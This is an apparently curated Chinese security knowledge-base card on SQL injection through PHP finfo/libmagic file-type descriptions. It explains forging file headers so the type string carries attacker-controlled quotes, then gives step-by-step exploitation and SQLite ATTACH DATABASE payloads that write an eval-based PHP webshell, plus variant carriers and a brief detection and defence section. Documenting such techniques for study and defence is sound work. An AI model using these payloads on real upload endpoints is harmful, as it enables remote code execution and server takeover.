---
id: web-generic-sqli-finfo-filetype-quote-injection
title: finfo 文件类型识别结果拼接 SQL 注入：伪造文件头让 libmagic 输出可控单引号，SQLite ATTACH 落 PHP webshell
type: scenario
domain: web
path: web/generic/sqli
technique: finfo-filetype-output-sql-injection
tags:
- php
- sqli
- sqlite
- finfo
- libmagic
- file-upload
- magic-bytes
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1226
  verified_at: '2026-12-14T06:58:17+08:00'
  notes: 已对照原文核对：finfo 类型描述拼入 INSERT、0xfb01 得到 QDOS object 引号形态、0x1f9d compress'd data 不可控、SQLite ATTACH 两段式写 z.php 与原文一致；另列 TeX DVI/JPEG EXIF/#! /gz 载体与原文一致；libmagic 版本差异已注明，未设 affected_versions；图片为外链未落盘按正文核对
url: /docs/web/generic/sqli/web-generic-sqli-finfo-filetype-quote-injection/
draft: false
kb_aliases:
- finfo SQL 注入
- libmagic 输出注入
- 文件类型识别结果注入
- QDOS object 注入
- 上传文件头 SQL 注入
---

## 一句话结论

当上传处理代码把 `(new finfo)->file($tmp)` 识别出的文件类型字符串直接拼进 SQL（如 `INSERT ... VALUES ('<类型>')`）时，攻击者虽不能控制文件名，却能通过伪造文件头让 libmagic 返回含单引号的类型描述（如 `QDOS object ''`），并在引号之间夹带可控数据，从而把"文件类型展示"变成 SQL 注入点；在 SQLite + 可写当前目录下再用 `ATTACH DATABASE` 落 PHP webshell 完成 RCE。

## 原理

- **数据流**：上传逻辑对临时文件调用 `finfo` 取 MIME/类型描述，再把描述字符串拼接到 SQL 语句里执行；文件名不可控并不影响该注入点，因为进入 SQL 的是文件内容识别结果。
- **libmagic 的描述可被文件内容影响**：许多文件类型的 magic 描述会把文件头后的部分字节作为描述内容输出（如 `QDOS object '...'`），其中可能自带单引号；攻击者可控的字节就落在引号之间，等价于拿到一个可注入的字符串片段。
- **如何找到可用的文件类型**：对文件头做小范围 fuzz（如 0x00-0xff 两两组合），观察 `finfo` 输出；挑出"输出含单引号且引号内数据可控"的类型。原文在 `0xfb 0x01` 头得到 `QDOS object ''` 形态（实测会吃掉一个字符，需调整载荷），另一个候选 `0x1f 0x9d` 输出 `compress'd data` 含引号但引号内不可控。
- **为什么能写 webshell**：SQLite 支持 `ATTACH DATABASE '<file>' AS t` 把新文件挂成数据库；把文件名设为 `z.php` 并建表、插入 `<?php ...?>`，该文件即成为"合法 SQLite 数据库 + 内含 PHP 代码"的混合文件；若当前目录是 Web 可访问且可写目录，访问 `z.php` 时 PHP 解析器会执行其中的代码（SQLite 二进制头部作为普通输出）。注入语句长度有限时，可分两次请求先建表、再插入。
- **同类"可控类型描述"载体**（原文列出的其它选手解法）：TeX DVI（`0xf7 0x02` 头，填充数据后完全可控）、JPEG 的 EXIF Comment/Software 段（可用 `exiftool -comment=... -software=...` 写入）、`#!` 开头的脚本文件、gzip 文件（文件名或内容可控）。

## 触发条件

- 上传接口用 `finfo`/`Fileinfo` 识别类型，并把识别结果字符串拼接进 SQL 执行（未用预处理参数化）；
- 数据库为 SQLite 且当前工作目录可写、可被 Web 访问（或存在其它文件写落地路径）；
- 攻击者能控制上传文件的字节内容与文件头（能上传任意内容）；
- 找到一种 libmagic 输出含可控单引号的文件类型。

## 利用步骤

1. 审计/黑盒确认类型描述进入了 SQL（报错、布尔差异或时间盲注可观察）。
2. 本地用同版本 PHP 的 `finfo` 对 0x00-0xff 两字节文件头批量 fuzz，筛出输出含单引号且引号内可控的类型（如 `0xfb01` 的 QDOS 描述）。
3. 调整文件头后的字节，使类型描述中的引号闭合后接注入语句，先做最小验证（如 `AND 1=1`/`AND 1=2`）。
4. 用 `ATTACH DATABASE 'z.php' AS t;create TABLE t.e (d text);/*` 建立数据库与表（`/*` 注释掉后续拼接的 SQL）。
5. 再用 `ATTACH DATABASE 'z.php' AS t;insert INTO t.e (d) VALUES ('<?php eval($_POST[a])?>');/*` 写入 PHP 代码（长度受限时分两次）。
6. 访问 Web 目录下的 `z.php`，用密码 `a` 连接执行命令。

## PoC

注入语句（原文两段式，需按 finfo 输出的引号结构把前后缀补进上传文件内容）：

```sql
ATTACH DATABASE 'z.php' AS t;create TABLE t.e (d text);/*
ATTACH DATABASE 'z.php' AS t;insert INTO t.e (d) VALUES ('<?php eval($_POST[a])?>');/*
```

文件头候选：`0xfb 0x01`（QDOS object，引号内可控，注意字符被吞需调整）；`0x1f 0x9d`（compress'd data，仅含引号）；其它载体见变体。

## 变体与关联

- 变体：JPEG EXIF Comment/Software 段写注入载荷（`exiftool -overwrite_original -comment="<payload>" 1.jpg`）；TeX DVI `0xf702` 头后填充可控数据；`#!` 脚本；gzip 的文件名或内容。
- 关联：[[web-generic-sqli-sqlite-attach-database-php-webshell-proxy-ssrf]]（SQLite ATTACH 写 PHP webshell 的落地与访问细节）；其它"上传内容进入二次处理"的注入卡。
- 边界：SQL 使用参数化/预处理时注入不成立；libmagic 版本差异会影响描述文本与可控性，需按目标版本实测；当前目录不可写或不可访问时 ATTACH 写马失败。

## 检测与防御

- 检测：上传后 SQL 报错或异常行为随文件内容变化；`finfo` 输出中出现 `'`、`ATTACH`、`/*` 等异常片段；Web 目录出现 `z.php` 等非预期文件。
- 防御：SQL 一律使用预处理参数化；不要把 `finfo`/MIME 识别结果拼进 SQL；对上传文件重命名并存储在 Web 根之外；SQLite 目录不可写/不可访问。
